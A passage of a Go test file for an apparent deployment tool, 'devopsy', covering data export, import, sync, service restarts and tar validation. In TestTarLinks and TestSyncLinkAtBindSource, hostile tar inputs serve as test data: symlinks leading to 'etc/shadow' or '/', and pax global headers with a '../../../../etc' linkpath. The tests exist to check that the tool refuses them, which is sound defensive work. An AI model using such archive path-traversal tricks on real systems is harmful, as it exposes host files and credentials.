			t.Errorf("a tar reaching out of its entries, %s, not said so:\n%s", c.name, errs)
		}
	}
	// Without data, with data no copy carries, unknown: refused.
	if _, errs, code := s.runIO([]string{"FAKE_APP=none"}, nil, "--export", "app"); code == 0 || !strings.Contains(errs, "app has no data: label it devopsy.data=true (its entries of mnt are copied; devopsy.data.copy=custom for the data capability's scripts)") {
		t.Errorf("no data (%d):\n%s", code, errs)
	}
	for _, flag := range []string{"--export", "--import"} {
		if _, errs, code := s.runIO([]string{"FAKE_APP=keep"}, []byte("x"), flag, "app"); code == 0 || !strings.Contains(errs, "app has data no copy carries (devopsy.data.copy=none): --export and --import leave it out") {
			t.Errorf("%s of a copy of none (%d):\n%s", flag, code, errs)
		}
	}
	if _, errs, code := s.runIO([]string{"FAKE_APP=keep"}, nil, "--export", "nope"); code == 0 || !strings.Contains(errs, "no service nope in the project (with data a copy carries: db)") {
		t.Errorf("unknown (%d):\n%s", code, errs)
	}
	if out, _, code := s.runIO(nil, nil, "--export", "--help"); code != 0 || !strings.Contains(string(out), "Usage: devopsy [@<target>] --export <service>") {
		t.Errorf("--export --help (%d):\n%s", code, out)
	}
	if out, _, code := s.runIO(nil, nil, "@prod", "--import", "--help"); code != 0 || !strings.Contains(string(out), "Usage: devopsy [@<target>] --import <service> [--yes]\n       devopsy @<target> --import <service> [--accept-image <service>] [--yes]\n       devopsy @<target> --import <service> --resolved [--yes]") {
		t.Errorf("@prod --import --help (%d):\n%s", code, out)
	}
	s.logs()

	// An export interrupted: its process group ended, the service back.
	exportStarted, exportStopped := filepath.Join(t.TempDir(), "started"), filepath.Join(t.TempDir(), "stopped")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\ntrap 'touch \"$FAKE_STOPPED\"; exit 1' TERM\necho partial\ntouch \"$FAKE_STARTED\"\nsleep 20 &\nwait\n", 0o755)
	cmd := exec.Command(binary, "--export", "db")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_DB=stream+own", "FAKE_STARTED="+exportStarted, "FAKE_STOPPED="+exportStopped)
	var eout, eerr bytes.Buffer
	cmd.Stdout, cmd.Stderr = &eout, &eerr
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	waitFile(t, exportStarted, "the export", startWait, func() string { return eerr.String() })
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	waitFile(t, exportStopped, "the export's end", 10*time.Second, func() string { return eerr.String() })
	if docker, _ := s.logs(); cmd.ProcessState.ExitCode() == 0 || !strings.Contains(eerr.String(), "export db: interrupted: what went to stdout is incomplete") || !strings.Contains(docker, " start db app") {
		t.Errorf("interrupted export (%d):\n%s\n%s", cmd.ProcessState.ExitCode(), eerr.String(), docker)
	}
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1 from $COMPOSE_PROJECT_NAME custom=$DEVOPSY_DATA_CUSTOM stop=$DEVOPSY_DATA_STOP\"\n", 0o755)

	// A failing import (once it wrote) keeps what it stopped down, said
	// with the way to start it; the spool goes. Without a target no
	// mark.
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n[ -z \"${FAKE_FAIL_IMPORT:-}\" ] || exit 4\n{ echo \"import $1 into $COMPOSE_PROJECT_NAME\"; cat; } > \"$FAKE_IMPORTED\"\n", 0o755)
	if _, errs, code := s.runIO(append(stopped, "FAKE_FAIL_IMPORT=1"), []byte("rows\n"), "--import", "db"); code == 0 || !strings.Contains(errs, "import db: exit status 4") || !strings.Contains(errs, "the import of db did not complete: db's data may be partial\ndevopsy: | db and app stay down\n") || !strings.Contains(errs, "$ devopsy start db app") {
		t.Errorf("failing import (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, " stop db app") || strings.Contains(docker, " start ") {
		t.Errorf("failing import, db and app restarted:\n%s", docker)
	}
	if m := importSpools(s.dot); len(m) > 0 {
		t.Errorf("spools left after a failing import: %v", m)
	}
	if fileExists(filepath.Join(s.project, remote.SyncIncompleteFile)) || fileExists(filepath.Join(s.dot, remote.SyncIncompleteFile)) {
		t.Errorf("a local import left a mark")
	}
	os.Remove(s.log + ".stopped.shop")
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\n{ echo \"import $1 into $COMPOSE_PROJECT_NAME\"; cat; } > \"$FAKE_IMPORTED\"\n", 0o755)

	// A stop that fails partway (FAIL_STOP: db stopped all the same, as
	// when Ctrl-C reaches docker compose stop, whose request the daemon
	// carries out) still brings db back: an export or an import that
	// stopped it restores it, whatever happened.
	//
	// Bug: stopFor (now stopSet) returned its no-op restore with the stop's error, so
	// db stays down after a failed --export or --import.
	for _, args := range [][]string{{"--export", "db"}, {"--import", "db"}} {
		_, errs, code := s.runIO(append(stopped, "FAIL_STOP=shop"), []byte("rows\n"), args...)
		if docker, _ := s.logs(); code == 0 || !strings.Contains(docker, " stop db") || !strings.Contains(docker, " start db") {
			t.Errorf("%s after a stop that failed (%d), db left down:\n%s\n%s", args[0], code, errs, docker)
		}
		// The fake's memory of what is stopped: db running again for what
		// follows.
		os.Remove(s.log + ".stopped.shop")
	}

	// A stream's import that fails, not stopped for it: what it started
	// in the service may load on, so the service and what depends on it
	// are stopped, never started again, its one-off removed, and the data
	// said partial.
	write(t, s.log+".shop", "FAKE_ONEOFF=db\n", 0o644)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\nexit 4\n", 0o755)
	if _, errs, code := s.runIO(append(env, "FAKE_DB=stream"), []byte("rows\n"), "--import", "db"); code == 0 || !strings.Contains(errs, "the import of db did not complete: db's data may be partial\ndevopsy: | db and app stay down\n") {
		t.Errorf("a failing import of a running stream (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f shop-db-run-1") || !strings.Contains(docker, " stop db app") || strings.Contains(docker, " start ") {
		t.Errorf("a failing import of a running stream, docker:\n%s", docker)
	}
	write(t, s.log+".shop", "", 0o644)
	os.Remove(s.log + ".stopped.shop")
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\n{ echo \"import $1 into $COMPOSE_PROJECT_NAME\"; cat; } > \"$FAKE_IMPORTED\"\n", 0o755)

	// A stream down before its import is stopped again after it.
	if _, errs, code := s.runIO(append(env, "FAKE_DB=stream", "FAKE_DB_DOWN=1"), []byte("rows\n"), "--import", "db"); code != 0 || !strings.Contains(errs, "devopsy: stopping db again: it was down before") {
		t.Errorf("import of a stream that was down (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "up -d --wait --no-deps db") || strings.Index(docker, " stop db") < strings.Index(docker, "up -d --wait --no-deps db") {
		t.Errorf("down stream import:\n%s", docker)
	}
	// Its up failing (FAIL_UP: docker compose up -d --wait, whose
	// container Compose started and left running, unhealthy or late)
	// stops it again too: it was down before, and nothing was imported.
	//
	// Bug: upFor returns its no-op down with the up's error, so a
	// service down on purpose is left running after a failed import.
	if _, errs, code := s.runIO(append(env, "FAKE_DB=stream", "FAKE_DB_DOWN=1", "FAIL_UP=shop"), []byte("rows\n"), "--import", "db"); code == 0 {
		t.Errorf("import of a stream that was down, its up failing (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "up -d --wait --no-deps db") || strings.Index(docker, " stop db") < strings.Index(docker, "up -d --wait --no-deps db") {
		t.Errorf("a stream down before its import, its up failing, left up:\n%s", docker)
	}

	// A tar cut right after a member lists fine, but has no end blocks:
	// refused, nothing emptied.
	two := tarOf(t, map[string]string{"storage/a.txt": "aaaa", "storage/b.txt": "bbbb"})
	if _, errs, code := s.runIO(nil, two[:1024], "--import", "app"); code == 0 || !strings.Contains(errs, "no end-of-archive blocks") || readString(filepath.Join(mnt, "storage", "new.txt")) != "new\n" {
		t.Errorf("tar cut at a member (%d):\n%s", code, errs)
	}
	// The same cut after a member whose data ends in zeros (a sparse file,
	// a database's preallocated pages): its last 1024 bytes are no
	// end-of-archive blocks.
	zeros := tarOf(t, map[string]string{"storage/a.img": strings.Repeat("\x00", 4096), "storage/b.txt": "bbbb"})
	if _, errs, code := s.runIO(nil, zeros[:512+4096], "--import", "app"); code == 0 || readString(filepath.Join(mnt, "storage", "new.txt")) != "new\n" {
		t.Errorf("tar cut after a member ending in zeros (%d):\n%s", code, errs)
	}
	// A tar starting with a pax global header (git archive writes one,
	// with the commit) carries storage alone: imported, as tar extracts
	// it.
	//
	// Bug: tarEntries takes the global header for a member, an entry
	// named pax_global_header that app does not mount, and refuses the
	// tar, which tar -t (it lists no global header) and tar -x take.
	var global bytes.Buffer
	gw := tar.NewWriter(&global)
	if err := gw.WriteHeader(&tar.Header{Typeflag: tar.TypeXGlobalHeader, Name: "pax_global_header", PAXRecords: map[string]string{"comment": "0123456789abcdef"}}); err != nil {
		t.Fatal(err)
	}
	if err := gw.WriteHeader(&tar.Header{Name: "storage/new.txt", Mode: 0o644, Size: 4, Typeflag: tar.TypeReg}); err != nil {
		t.Fatal(err)
	}
	if _, err := gw.Write([]byte("new\n")); err != nil {
		t.Fatal(err)
	}
	if err := gw.Close(); err != nil {
		t.Fatal(err)
	}
	if _, errs, code := s.runIO(nil, global.Bytes(), "--import", "app"); code != 0 || readString(filepath.Join(mnt, "storage", "new.txt")) != "new\n" {
		t.Errorf("a tar with a pax global header (%d):\n%s", code, errs)
	}
	s.logs()

	// On a target: the same, in its current release, under its release
	// lock, shared for an export, its own for an import.
	s.releaseProd(nil)
	write(t, s.log+".shop-prod", "FAKE_DB=stream\n", 0o644)
	out, errs, code = s.runIO(env, nil, "@prod", "--export", "db")
	docker, _ = s.logs()
	if code != 0 || string(out) != "dump of db from shop-prod custom=db stop=\n" || !strings.Contains(docker, "flock -n -s 9\nflock -n 5\n") {
		t.Fatalf("@prod --export (%d): %q\n%s\n%s", code, out, errs, docker)
	}
	// An import asks for the environment's name, on the terminal: without
	// one, --yes.
	os.Remove(imported)
	if _, errs, code := s.runIO(env, []byte("rows\n"), "@prod", "--import", "db"); code == 0 || !strings.Contains(errs, "devopsy: error: nothing imported: no terminal to confirm it on\ndevopsy: | this replaces db's data on @prod (devopsy@one:shop/prod)") || !strings.Contains(errs, "devopsy: | add --yes, the same data on stdin:\ndevopsy: | $ devopsy @prod --import db --yes\n") || readString(imported) != "" {
		t.Errorf("@prod --import without --yes (%d):\n%s", code, errs)
	}
	// The receive is said, then its size, with its time: a long one is silence otherwise.
	if _, errs, code := s.runIO(env, []byte("rows\n"), "@prod", "--import", "db", "--yes"); code != 0 || readString(imported) != "import db into shop-prod\nrows\n" ||
		!strings.Contains(errs, "devopsy: receiving db's data (nothing stops until it is all here)\n") || !regexp.MustCompile(`\ndevopsy: received 5 B \(\S+\)\n`).MatchString(errs) {
		t.Fatalf("@prod --import (%d): %q\n%s", code, readString(imported), errs)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "flock -n 9\n") || strings.Contains(docker, "flock -n -s 9") {
		t.Errorf("@prod --import lock:\n%s", docker)
	}
	if m := importSpools(filepath.Join(s.root, "shop", "prod")); len(m) > 0 {
		t.Errorf("spools left on the server: %v", m)
	}
	// The server's side only imports what ends with the end line, found
	// in the stream (a cut session reaches it as a plain EOF), and only
	// once a byte follows it, the session's go for the first write.
	os.Remove(imported)
	prod := filepath.Join(s.root, "shop", "prod", "current")
	for stdin, want := range map[string]string{"rows\n": "the data stopped before its end", "rows\nEND\x00": "", "rows\nEND": "the session ended before the import started: nothing imported", "END": "nothing on stdin"} {
		cmd := exec.Command(binary, "--import", "db", "--yes")
		cmd.Dir = prod
		cmd.Env = append(append([]string{}, s.env...), append(env, "PWD="+prod, "DEVOPSY_INTERNAL_IMPORT_END=END")...)
		cmd.Stdin = strings.NewReader(stdin)
		out, err := cmd.CombinedOutput()
		if want == "" {
			if err != nil || readString(imported) != "import db into shop-prod\nrows\n" {
				t.Errorf("complete, end line taken off: %v %q\n%s", err, readString(imported), out)
			}
		} else if err == nil || !strings.Contains(string(out), want) {
			t.Errorf("%q: %v\n%s", stdin, err, out)
		}
	}
	s.logs()
	// The laptop case: prod's files into the local project.
	out, errs, code = s.runIO(nil, nil, "@prod", "--export", "app")
	if code != 0 {
		t.Fatalf("@prod --export app (%d):\n%s", code, errs)
	}
	if _, errs, code := s.runIO(nil, out, "--import", "app"); code != 0 || readString(filepath.Join(mnt, "storage", "file.txt")) != "from prod\n" {
		t.Errorf("prod's storage locally (%d):\n%s", code, errs)
	}
	if _, err := os.Stat(filepath.Join(mnt, "storage", "new.txt")); err == nil {
		t.Errorf("the local entry was not replaced")
	}
	os.Remove(s.log + ".shop-prod")
}

// tarEntries refuses the members whose names would not be where they
// land (review of 2026-10-23, round 4), and takes a symbolic link's
// target as the data, wherever it leads; a bind source through the
// tar's links is judged by where it leads as the host resolves it
// (linkAtBind, tarLinks.walkMnt): through mnt only back into its entry,
// however path.Clean reads the way, a loop refused. A pax global
// header is no member, but GNU tar applies its records (linkpath, path,
// size...) to every member after it, where archive/tar, which the check
// reads the tar with, applies none (checked in devopsy.internal/util:5, GNU tar
// 1.35, 2026-10-24: a global linkpath made storage/x -> sub into storage/x
// -> ../../../../etc): a global header carrying anything but the export's
// own record (images.ExportKey), wherever it is, must be refused, or the
// check judges links GNU tar never writes.
func TestTarLinks(t *testing.T) {
	t.Parallel()
	sym := func(name, target string) *tar.Header {
		return &tar.Header{Name: name, Typeflag: tar.TypeSymlink, Linkname: target, Mode: 0o777}
	}
	global := func(records map[string]string) *tar.Header {
		return &tar.Header{Typeflag: tar.TypeXGlobalHeader, PAXRecords: records}
	}
	hard := func(name, target string) *tar.Header {
		return &tar.Header{Name: name, Typeflag: tar.TypeLink, Linkname: target, Mode: 0o644}
	}
	file := func(name string) *tar.Header { return &tar.Header{Name: name, Typeflag: tar.TypeReg, Mode: 0o644} }
	dir := func(name string) *tar.Header { return &tar.Header{Name: name, Typeflag: tar.TypeDir, Mode: 0o755} }
	for _, c := range []struct {
		name    string
		members []*tar.Header
		refused string
		// bind, a bind source under mnt, is refused by linkAtBind with
		// atBind (passes when empty).
		bind, atBind string
	}{
		{"links within their entry", []*tar.Header{
			dir("storage/"), dir("storage/sub/"), file("storage/sub/f"),
			sym("storage/a", "sub/f"), sym("storage/sub/b", "../f"), sym("storage/self", "."),
			sym("storage/c", "self/sub/./f"), sym("storage/d", "sub/"), sym("storage/sub/up", ".."),
			sym("storage/e", "sub/up/sub/f"), sym("storage/dangling", "gone/away"),
			hard("storage/h", "storage/sub/f"), hard("./storage/i", "./storage/sub/f"),
		}, "", "", ""},
		{"links leading anywhere, the data's own", []*tar.Header{
			dir("storage/"), sym("storage/abs", "/app/storage/f"), sym("storage/root", "/"), sym("storage/db", "../db/x"),
		}, "", "", ""},
		{"through a link to the entry, path.Clean inside", []*tar.Header{
			dir("storage/"), sym("storage/x", "."), sym("storage/w", strings.Repeat("x/", 3)+strings.Repeat("../", 3)+"etc/shadow"),
		}, "", "storage/w", "leads out of mnt/storage, above mnt"},
		{"through a link to a parent, path.Clean inside", []*tar.Header{
			dir("storage/sub/"), sym("storage/sub/up", ".."), sym("storage/w", "sub/up/../x"),
		}, "", "storage/w", "leads out of mnt/storage, into mnt/x"},
		{"a link in a subdirectory through another", []*tar.Header{
			dir("storage/sub/"), sym("storage/x", "."), sym("storage/sub/up", "../x/.."),
		}, "", "storage/sub/up", "leads out of mnt/storage, to mnt itself"},
		{"out and back through mnt", []*tar.Header{
			file("storage/b"), sym("storage/a", "../storage/b"),
		}, "", "storage/a", ""},
		{"a loop", []*tar.Header{
			sym("storage/a", "b"), sym("storage/b", "a"),
		}, "", "storage/a", "follows more than 40 links"},
		{"a member below a link", []*tar.Header{
			sym("storage/x", "sub"), dir("storage/sub/"), file("storage/x/f"),
		}, "storage/x/f is below the link storage/x", "", ""},
		{"a link and a directory of one name", []*tar.Header{
			sym("storage/x", "sub"), dir("storage/x/"),
		}, "storage/x is a link and another member of the same name", "", ""},
		{"a hard link to a link", []*tar.Header{
			dir("storage/sub/"), file("storage/f"), sym("storage/sub/s", "../f"), hard("storage/h", "storage/sub/s"),
		}, "storage/h is a hard link to the link storage/sub/s", "", ""},
		{"a hard link below a link", []*tar.Header{
			file("storage/f"), sym("storage/x", "."), hard("storage/h", "storage/x/f"),
		}, "storage/h is a hard link below the link storage/x", "", ""},
		{"the export's record alone in a global header", []*tar.Header{
			global(map[string]string{images.ExportKey: "image\tapp\tmariadb:11.8\tsha256:own\tmariadb@sha256:own\n"}),
			dir("storage/"), sym("storage/x", "sub"),
		}, "", "", ""},
		{"a global linkpath beside the export's record", []*tar.Header{
			global(map[string]string{images.ExportKey: "image\tapp\tmariadb:11.8\tsha256:own\tmariadb@sha256:own\n", "linkpath": "../../../../etc"}),
			dir("storage/"), sym("storage/x", "sub"),
		}, "*", "", ""},
		{"a global linkpath after a member", []*tar.Header{
			dir("storage/"), global(map[string]string{"linkpath": "../../../../etc"}), sym("storage/x", "sub"),
		}, "*", "", ""},
	} {
		var b bytes.Buffer
		tw := tar.NewWriter(&b)
		for _, h := range c.members {
			if err := tw.WriteHeader(h); err != nil {
				t.Fatal(err)
			}
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		spool := filepath.Join(t.TempDir(), "spool")
		write(t, spool, b.String(), 0o644)
		es, err := tarEntries(spool)
		if c.bind != "" && err == nil {
			err = linkAtBind(es[0], []cli.SyncService{{Name: "app", Binds: []string{c.bind}}})
			if c.atBind == "" && err != nil {
				t.Errorf("%s: a bind of %s refused: %v", c.name, c.bind, err)
			} else if c.atBind != "" && (!errors.Is(err, errOutside) || !strings.Contains(err.Error(), c.atBind)) {
				t.Errorf("%s: a bind of %s: %v, want %q", c.name, c.bind, err, c.atBind)
			}
			continue
		}
		switch {
		case c.refused == "" && err != nil:
			t.Errorf("%s: refused: %v", c.name, err)
		// "*": refused, however it is said.
		case c.refused == "*" && !errors.Is(err, errOutside) && !errors.Is(err, errMember):
			t.Errorf("%s: %v, want refused", c.name, err)
		case c.refused != "" && c.refused != "*" && (!errors.Is(err, errOutside) || !strings.Contains(err.Error(), c.refused)):
			t.Errorf("%s: %v, want %q", c.name, err, c.refused)
		}
	}
}

// waitFile waits for a file to exist, up to within: startWait for what
// the test then acts on, the behavior's own bound for what it checks.
func waitFile(t *testing.T, path, what string, within time.Duration, out func() string) {
	t.Helper()
	for start := time.Now(); ; time.Sleep(50 * time.Millisecond) {
		if _, err := os.Stat(path); err == nil {
			return
		}
		if time.Since(start) > within {
			t.Fatalf("%s never happened:\n%s", what, out())
		}
	}
}

// A prepare that fails before anything stops restores nothing: a db down
// before the sync stays down, whether the hook fails or the import check
// does; and an own service without a container is only created on a
// first release (no containers at all), never in a project that has
// others.
func TestSyncPrepareFailsKeepsDown(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "data", "prepare"), "#!/bin/sh\n[ \"${FAIL_PREPARE:-}\" != \"$1\" ]\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	dev := "shop-dev compose -f " + filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")
	for _, c := range []struct{ name, labels string }{{"prepare hook", ""}, {"no import", "FAKE_DB=stream+own"}} {
		s.labels(c.labels)
		out, code := s.run([]string{"FAIL_PREPARE=child", "FAKE_DB_DOWN=1"}, "@dev", "--sync", "--yes")
		docker, _ := s.logs()
		if code == 0 || strings.Contains(docker, dev+" start db") || strings.Contains(docker, dev+" stop") {
			t.Errorf("%s (%d):\n%s\n%s", c.name, code, out, docker)
		}
	}
	s.labels("")
	// finish with a record, db without a container, app with one: db is
	// not created.
	write(t, filepath.Join(s.root, "shop", "dev", ".devopsy-sync.services"), "", 0o644)
	cmd := exec.Command(binary, "--sync-services", "finish", "go")
	cmd.Dir = filepath.Join(s.root, "shop", "dev", "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir, "FAKE_ABSENT=db")
	if out, err := cmd.CombinedOutput(); err != nil || strings.Contains(string(out), "creating") {
		t.Errorf("finish, db absent among others: %v\n%s", err, out)
	}
	if docker, _ := s.logs(); strings.Contains(docker, "up -d --wait db") {
		t.Errorf("a removed db created:\n%s", docker)
	}
}

// A record naming a service the project no longer has (stopped by a sync
// that could not bring it back, then dropped from compose.yaml, its
// container left exited) fails nothing: what a sync stopped comes back
// when the project still has it.
//
// Bug: restoreServices starts every service the record names, and
// Compose refuses one the project does not have (no such service): the
// sync fails, the record stays, and every later sync fails the same way.
// It should leave out what the project no longer has.
func TestSyncRecordedStopGone(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	record := filepath.Join(s.root, "shop", "dev", syncState)
	write(t, record, "stop worker sync.1\n", 0o644)
	write(t, s.log+".shop-dev", "FAKE_ORPHANS=worker\n", 0o644)
	defer os.Remove(s.log + ".shop-dev")
	s.logs()
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code != 0 || fileExists(record) {
		t.Errorf("a sync whose record names a service gone (%d), record left %v:\n%s", code, fileExists(record), out)
	}
}

// A service labeled devopsy.data.stop=own stays down on the child for the
// whole sync, and after a copy that did not complete: a stream's import
// never brings up what it depends on, which Compose would start too (here
// db, stopped for the sync; app stops with it, depending on it). The same
// on a first release that finds containers (a first one killed before its
// down left them): db, stopped by its sync, stays down.
//
// Bug: on a first release the import brings app up with what it depends
// on (no --no-deps: a first release is taken for one with nothing
// stopped), so Compose starts db, which this sync stopped, and it runs
// on the partial copy. It should stay down, as on a later sync.
func TestSyncImportUpKeepsStoppedDown(t *testing.T) {
	t.Parallel()
	for _, first := range []bool{false, true} {
		s := newSyncSetup(t)
		caps := filepath.Join(s.dot, "capabilities", "data")
		write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
		write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n[ ! -e \"$DOCKER_LOG.failimport.$1\" ]\n", 0o755)
		s.releaseProd(nil)
		args := []string{"@dev", "--release"}
		if !first {
			if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
				t.Fatalf("release (%d):\n%s", code, out)
			}
			args = []string{"@dev", "--sync", "--yes"}
		}
		s.labels("FAKE_APP=stream\nFAKE_DB=stream+own\nFAKE_UP_DEPS=1")
		write(t, s.log+".failimport.app", "", 0o644)
		s.logs()
		out, code := s.run(nil, args...)
		if code == 0 || !strings.Contains(out, "db and app stay down") || !fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
			t.Fatalf("first release %v: app's import fails after db's (%d):\n%s", first, code, out)
		}
		if stopped := readString(s.log + ".stopped.shop-dev"); !slices.Contains(strings.Fields(stopped), "db") {
			t.Errorf("first release %v: db, stopped for the sync, is up on a partial copy:\n%s", first, out)
		}
		s.labels("")
	}
}

// Across servers, a sync cancelled during a stream's import stops the
// import on the child, though its session outlives devopsy's ssh: the
// pipe the push keeps open as its stdin closes, and the import ends its
// hook and removes the spool. On macOS (no /proc) that pipe is all that
// ends it: the child's holder signals only an import it finds there.
//
// Not parallel: it checks the import ends within 10 s of the operator's
// exit, which a loaded macOS runner once missed (the push and import
// lines never came, the holder's did); a failure lists the processes
// left, to tell a stall from a slow run.
func TestSyncImportCancelled(t *testing.T) {
	s := newSyncSetup(t)
	tmp := t.TempDir()
	started, stopped := filepath.Join(tmp, "started"), filepath.Join(tmp, "stopped")
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ntrap 'touch \"$FAKE_STOPPED\"; exit 1' TERM\ntouch \"$FAKE_STARTED\"\nsleep 20 &\nwait\n", 0o755)
	s.releaseProd(nil)
	env := []string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}
	if out, code := s.run(env, "@devopsy@two:dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	s.labels("FAKE_DB=stream")
	defer s.labels("")

	outFile, err := os.CreateTemp(tmp, "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@devopsy@two:dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append(append([]string{}, s.env...), env...), "FAKE_STARTED="+started, "FAKE_STOPPED="+stopped, "FAKE_SSH_DETACH=1", "FAKE_IMPORT_DETACH=1")
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	out := func() string {
		ps, _ := exec.Command("ps", "-A", "-o", "pid=,ppid=,pgid=,stat=,command=").Output()
		var left []string
		for _, l := range strings.Split(string(ps), "\n") {
			if strings.Contains(l, filepath.Dir(s.root)) || strings.Contains(l, binary) || strings.Contains(l, "sleep 20") {
				left = append(left, l)
			}
		}
		return readString(outFile.Name()) + readString(s.log) + "processes:\n" + strings.Join(left, "\n")
	}
	waitFile(t, started, "the import", startWait, out)
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	waitFile(t, stopped, "the import's end", 10*time.Second, out)
	for start := time.Now(); ; time.Sleep(50 * time.Millisecond) {
		// A spool is named by its sync (remote.StreamSpool).
		if spools, _ := filepath.Glob(filepath.Join(s.root, "shop", "dev", ".devopsy-sync.stream.db*")); len(spools) == 0 {
			break
		}
		if time.Since(start) > 10*time.Second {
			t.Fatalf("the spool stays:\n%s", out())
		}
	}
}

// A sync copies the parent's symbolic links as they are, and the child's
// services start on them. Here mnt/storage/public, a bind source of app
// below an entry nobody owns (as a web server beside it binds), is a link
// to / in the parent's data (its app wrote it, or a restored snapshot's
// data had it): Docker mounts the host's root at the child's next start.
// A release and a rollback refuse such a bind over such a link (the
// mounts check); the data a sync brings must not start without the same
// check.
func TestSyncLinkAtBindSource(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.labels("FAKE_APP_MOUNT2=/storage/public")
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	out, code := s.run(nil, "@dev", "--release")
	docker, _ := s.logs()
	if target, err := os.Readlink(filepath.Join(s.mnt("dev"), "storage", "public")); code == 0 && err == nil && target == "/" {
		t.Errorf("the child's first release (%d) went live with mnt/storage/public, a bind source of app below its entry, the parent's link to %s: Docker mounts that path of the host:\n%s\n%s", code, target, out, docker)
	}
}

// A child's first release with a stream and an rsync service left
// running: the stream's import keeps its new container up, and finish
// creates every labeled service before its hook, which sanitizes through
// them; the record of the first release goes afterwards.
func TestSyncFirstReleaseCreates(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	write(t, filepath.Join(caps, "finish"), "#!/bin/sh\necho \"finish $1 $2: $(devopsy ps --services --status running | tr '\\n' ' ')\"\n", 0o755)
	s.releaseProd(nil)
	s.labels("FAKE_DB=stream")
	defer s.labels("")
	write(t, s.log+".shop-dev", "FAKE_DB=stream\nFAKE_ABSENT='app db'\n", 0o644)
	out, code := s.run(nil, "@dev", "--release")
	docker, _ := s.logs()
	dev := "shop-dev compose -f " + filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")
	if code != 0 {
		t.Fatalf("first release (%d):\n%s", code, out)
	}
	rest := docker
	for _, want := range []string{dev + " up -d --wait db\n", dev + " up -d --wait app db\n", dev + " ps --services --status running"} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s\n%s", want, out, docker)
		}
		rest = rest[i+len(want):]
	}
	if strings.Contains(docker, dev+" stop") || !strings.Contains(out, "devopsy: creating app and db") || strings.Index(out, "devopsy: creating app and db") > strings.Index(out, "finish child go") {
		t.Errorf("first release:\n%s\n%s", out, docker)
	}
	if _, err := os.Stat(filepath.Join(s.root, "shop", "dev", ".devopsy-sync.services")); err == nil {
		t.Errorf("the record stays")
	}
}

// A child's first release whose stream import failed takes down what it
// started (the stream's container), what it was left as into the
// server's log first,
// and leaves nothing current, which --status says: the next release is a
// first one again and must create every labeled service before finish
// child go, which sanitizes through them.
func TestSyncFirstReleaseRetryCreates(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n[ ! -e \"$DOCKER_LOG.failimport\" ]\n", 0o755)
	write(t, filepath.Join(caps, "finish"), "#!/bin/sh\necho \"finish $1 $2: $(devopsy ps --services --status running | tr '\\n' ' ')\"\n", 0o755)
	s.releaseProd(nil)
	s.labels("FAKE_DB=stream")
	defer s.labels("")
	write(t, s.log+".shop-dev", "FAKE_DB=stream\nFAKE_ABSENT='app db'\n", 0o644)
	write(t, s.log+".failimport", "", 0o644)
	if out, code := s.run(nil, "@dev", "--release"); code == 0 || s.current("dev") != "" || !strings.Contains(out, "no previous release to go back to") {
		t.Fatalf("a first release whose import fails (%d):\n%s", code, out)
	}
